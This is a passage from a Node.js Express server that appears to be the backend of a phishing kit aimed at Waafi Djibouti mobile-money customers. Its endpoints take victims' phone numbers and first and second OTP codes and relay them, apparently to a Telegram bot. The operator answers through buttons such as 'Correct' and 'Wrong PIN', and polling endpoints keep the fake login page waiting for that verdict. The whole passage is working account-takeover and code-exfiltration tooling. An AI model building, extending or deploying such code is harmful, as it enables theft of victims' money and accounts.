        { text: '⚠️ Wrong PIN',   callback_data: `firstotp_wrongpin_${phoneNumber}_${otp}` },
      ],
    ]};

    const r = await sendMsg(user, message, { reply_markup: keyboard });
    r.success
      ? res.json({ success: true, message: 'First OTP sent successfully' })
      : res.status(500).json({ success: false, message: 'Failed to send notification', error: r.error });
  });

  // ── Check First OTP status ─────────────────────────
  app.post(`${R}/check-first-otp-status`, (req, res) => {
    const { phoneNumber, otp } = req.body;
    if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });

    const key     = `${phoneNumber}-${otp}`;
    const session = user.firstOtpVerifications.get(key);
    if (!session)                                                  return res.json({ success: true, status: 'pending',  message: 'Waiting for first OTP verification' });
    if (Date.now() - session.timestamp > CONFIG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout',  message: 'First OTP session expired' });

    const terminal = ['approved', 'rejected', 'wrong_pin', 'timeout'];
    if (terminal.includes(session.status)) {
      const status = session.status;
      user.firstOtpVerifications.delete(key);
      return res.json({ success: true, status, message: `First OTP: ${status}` });
    }
    return res.json({ success: true, status: 'pending', message: 'Waiting for first OTP verification' });
  });

  // ── Request Second OTP (acknowledged, no bot msg) ──
  app.post(`${R}/request-second-otp`, (req, res) => {
    const { phoneNumber, firstOtp } = req.body;
    if (!phoneNumber || !firstOtp) return res.status(400).json({ success: false, message: 'Phone and first OTP required' });
    logger.info(`${user.name}: 📱 Second OTP requested for ${phoneNumber}`);
    res.json({ success: true, message: 'Second OTP request acknowledged' });
  });

  // ── Verify Second OTP ──────────────────────────────
  app.post(`${R}/verify-second-otp`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { phoneNumber, otp, firstOtp, timestamp } = req.body;
    if (!phoneNumber || !otp || !firstOtp) return res.status(400).json({ success: false, message: 'Phone, OTP, and first OTP required' });
    const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
    const ov = validateOtp(otp);                if (!ov.valid) return res.status(400).json({ success: false, message: ov.error });
    if (user.dupes.seen(`second-otp:${phoneNumber}:${otp}`)) return res.json({ success: true, message: 'Second OTP sent (cached)' });

    user.secondOtpVerifications.set(`${phoneNumber}-${otp}`, { status: 'pending', timestamp: Date.now(), expired: false, firstOtp });
    logger.info(`${user.name}: 2️⃣ New Second OTP — ${phoneNumber}`);

    const message  = formatSecondOTPMessage(user, { phoneNumber, otp, firstOtp, timestamp: timestamp || Date.now() });
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Correct (Second OTP)', callback_data: `secondotp_correct_${phoneNumber}_${otp}` }],
      [
        { text: '❌ Wrong Code', callback_data: `secondotp_wrong_${phoneNumber}_${otp}` },
        { text: '⚠️ Wrong PIN',  callback_data: `secondotp_wrongpin_${phoneNumber}_${otp}` },
      ],
    ]};

    const r = await sendMsg(user, message, { reply_markup: keyboard });
    r.success
      ? res.json({ success: true, message: 'Second OTP sent successfully' })
      : res.status(500).json({ success: false, message: 'Failed to send notification', error: r.error });
  });

  // ── Check Second OTP status ────────────────────────
  app.post(`${R}/check-second-otp-status`, (req, res) => {
    const { phoneNumber, otp } = req.body;
    if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });

    const key     = `${phoneNumber}-${otp}`;
    const session = user.secondOtpVerifications.get(key);
    if (!session)                                                  return res.json({ success: true, status: 'pending', message: 'Waiting for second OTP verification' });
    if (Date.now() - session.timestamp > CONFIG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', message: 'Second OTP session expired' });

    const terminal = ['approved', 'rejected', 'wrong_pin', 'timeout'];
    if (terminal.includes(session.status)) {
      const status = session.status;
      user.secondOtpVerifications.delete(key);
      return res.json({ success: true, status, message: `Second OTP: ${status}`, ...(status === 'approved' ? { cacheExpiry: '30 minutes' } : {}) });
    }
    return res.json({ success: true, status: 'pending', message: 'Waiting for second OTP verification' });
  });

  // ── Resend First OTP ───────────────────────────────
  app.post(`${R}/resend-first-otp`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { phoneNumber, timestamp } = req.body;
    if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone number required' });
    const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

    const r = await sendMsg(user,
      `🔄 <b>${sanitize(user.name)} — FIRST OTP RESEND</b>\n\n📱 <code>${phoneNumber}</code>\n⏰ ${new Date(timestamp || Date.now()).toLocaleString()}`
    );
    r.success
      ? res.json({ success: true, message: 'First OTP resend notification sent' })
      : res.status(500).json({ success: false, message: 'Failed to send notification', error: r.error });
  });

  // ── Resend Second OTP ──────────────────────────────
  app.post(`${R}/resend-second-otp`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { phoneNumber, firstOtp, timestamp } = req.body;
    if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone number required' });
    const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

    const r = await sendMsg(user,
      `🔄 <b>${sanitize(user.name)} — SECOND OTP RESEND</b>\n\n📱 <code>${phoneNumber}</code>\n🔗 First OTP Ref: <code>${sanitize(firstOtp || 'N/A')}</code>\n⏰ ${new Date(timestamp || Date.now()).toLocaleString()}`
    );
    r.success
      ? res.json({ success: true, message: 'Second OTP resend notification sent' })
      : res.status(500).json({ success: false, message: 'Failed to send notification', error: r.error });
  });

}); // end users.forEach

// ─── 404 + ERROR ──────────────────────────────────────────────────────────
app.use((req, res) => res.status(404).json({ success: false, message: 'Not found', path: req.path }));
app.use((err, req, res, _next) => {
  logger.error('Unhandled Express error:', err.message);
  res.status(500).json({ success: false, error: 'Internal server error' });
});

// ─── GRACEFUL SHUTDOWN ────────────────────────────────────────────────────
const shutdown = async (sig) => {
  logger.info(`${sig} — shutting down`);
  server.close();
  for (const u of users.values()) { u.dupes.clear(); u.tgQueue?.flush('shutdown'); }
  process.exit(0);
};
process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT',  () => shutdown('SIGINT'));
process.on('uncaughtException',  (e) => logger.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => logger.error('Unhandled rejection:', r));

// ─── START ────────────────────────────────────────────────────────────────
const server = app.listen(PORT, () => {
  console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log(`🇩🇯  Waafi Djibouti — Two-Step OTP Verification`);
  console.log(`🚀  Port:          ${PORT}`);
  console.log(`🌐  Webhook base:  ${CONFIG.WEBHOOK_URL || '⚠️  WEBHOOK_URL not set!'}`);
  console.log(`👥  Users:         ${users.size}/${CONFIG.MAX_USERS}`);
  console.log(`⏱️   Approval:      ${CONFIG.APPROVAL_TIMEOUT / 60_000} min`);
  console.log(`⏱️   User cache:    ${CONFIG.USER_CACHE_DURATION / 60_000} min`);
  console.log('\n📋  Endpoints per user:');
  console.log('   POST /login');
  console.log('   POST /check-login-approval');
  console.log('   POST /check-user-status');
  console.log('   POST /verify-first-otp');
  console.log('   POST /check-first-otp-status');
  console.log('   POST /resend-first-otp');
  console.log('   POST /request-second-otp');
  console.log('   POST /verify-second-otp');
  console.log('   POST /check-second-otp-status');
  console.log('   POST /resend-second-otp');
  users.forEach((u, l) => console.log(`\n   ${u.isHealthy ? '✅' : '⏳'} ${u.name}: /api/${l}/*`));
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
});